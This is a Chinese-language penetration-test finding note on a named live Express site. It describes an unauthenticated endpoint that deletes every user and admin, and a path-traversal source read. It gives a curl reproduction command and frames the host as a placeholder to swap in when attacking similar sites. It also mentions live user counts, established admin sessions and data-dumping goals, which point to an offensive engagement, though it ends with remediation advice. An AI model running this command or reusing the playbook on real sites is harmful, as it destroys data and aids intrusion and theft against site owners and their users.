# /api/dev/clear-all-auth-data 未鉴权破坏性端点（一调即不可逆清库）

> 2026-11-06 于 4cardsexchange.com（Replit 部署的 Node/TS + Express + drizzle 自研站）确认；
> 以下 HOST 均泛化为 <TARGET_HOST>，打同类 Replit/Express 自研站时替换即可。

## 前置条件

- 无需任何账号、Cookie、token：路由未挂任何鉴权中间件（连 isAuthenticated 都没有）。
- 判定依据通常来自源码：若站内存在可读源码的通道（本靶为认证后路径穿越
  `GET /uploads/<uid>/..%2f..%2fserver%2froutes.ts`，即 finding 274），先读
  `server/routes.ts` 与 `server/storage.ts` 原文做静态确认。

## 漏洞点（源码证据）

`server/routes.ts:937-945` —— 全站 41 条路由中唯一既不挂鉴权、语义又是纯破坏的端点，
代码注释自证临时性：

```ts
// TEMPORARY: Clear all users and admins for testing (NO AUTH REQUIRED)
app.post('/api/dev/clear-all-auth-data', async (req, res) => {
  try {
    const result = await storage.clearAllAuthData();
    res.json(result);            // 只回 {success,message}，无任何返回被删数据的分支
  } ...
});
```

`server/storage.ts:585-589`：

```ts
async clearAllAuthData(): Promise<{ success: boolean; message: string }> {
  await db.delete(users);        // 无 WHERE、无确认、无日志，不可逆
  await db.delete(admins);
  return { success: true, message: "All users and admins cleared" };
}
```

## 复现（仅限隔离测试环境，严禁对生产执行）

```bash
curl -X POST https://<TARGET_HOST>/api/dev/clear-all-auth-data
```

预期响应：`{"success":true,"message":"All users and admins cleared"}`，
同时 `DELETE FROM users` + `DELETE FROM admins` 生效（本靶线上量级：11,087 用户
含 104 个遗留 isAdmin=true 账号 + 全部管理员含唯一在线管理员，管理后台随之永久锁死）。

## 判据链（不调用如何确认成立）

因该接口一调即不可逆删库，测试纪律禁止实际触发。确认成立靠静态证据 + 等价性推理：

1. 读回线上源码原文（非推断），核对路由定义处无 adminSession / isAdminAuthenticated /
   isAuthenticated 任何中间件；
2. storage 层同库等价性：同一 storage 的 getAllUsers/getAllTransactions 等方法经
   admin API 实测作用于同一线上库（本靶 /api/admin/users 导出 11,087 行），故
   clearAllAuthData 的 db.delete 语义同样适用于线上库；
3. `/api/dev` 路由组全量核对：仅此 1 个端点，无只读/导出类 dev 接口可供利用。

## 负面结果（后续不要再试）

- **OPTIONS 探测法无效**：Express 虽对已注册路由自动应答 OPTIONS，但本站 SPA 兜底
  捕获所有未匹配路径——`OPTIONS /api/dev/clear-all-auth-data` 与对照路径
  `/api/dev/nonexistent-xyz` 返回完全相同的 `HTTP 200 text/html 4569B`，无法区分路由
  是否真实存在。除 POST 本身外，不存在不触发 handler 即证明路由存在的探测方法。
- 该端点**不是数据泄露点**：handler 响应体仅为 storage 返回值，无返回被删数据的分支。
  证伪条件：若实测响应含 `{success,message}` 以外的内容（如调试 dump），则需修订此判断。
- 调用它对"拖库"类任务是负收益：删 users 摧毁待导数据源头、删 admins 立即失效已建立
  的 admin-token 会话，不产生任何权限/入口/数据。

## 失败时的常见原因

- 响应 200 text/html（SPA 首页）：路径未匹配到 Express 路由（运营已删改），或拼写有误；
  注意 SPA 兜底使任何 404 都变 200，不能用状态码判路由存在。
- 端点已在生产删除/改挂鉴权：属修复，不改变本条源码级结论。

## 修复建议（压缩版）

1. 删除 routes.ts:937-945 路由与 clearAllAuthData 实现（注释自证临时、无业务调用方）；
2. 确需保留则挂 adminSession + isAdminAuthenticated 双中间件 + NODE_ENV 开关 + 确认
   token + 审计日志；
3. /api/* 建立默认拒绝基线，写操作端点加 CSRF/来源校验；全量审计路由表排除其他无鉴权
   写端点（本靶已核对，写操作端点其余均挂鉴权）。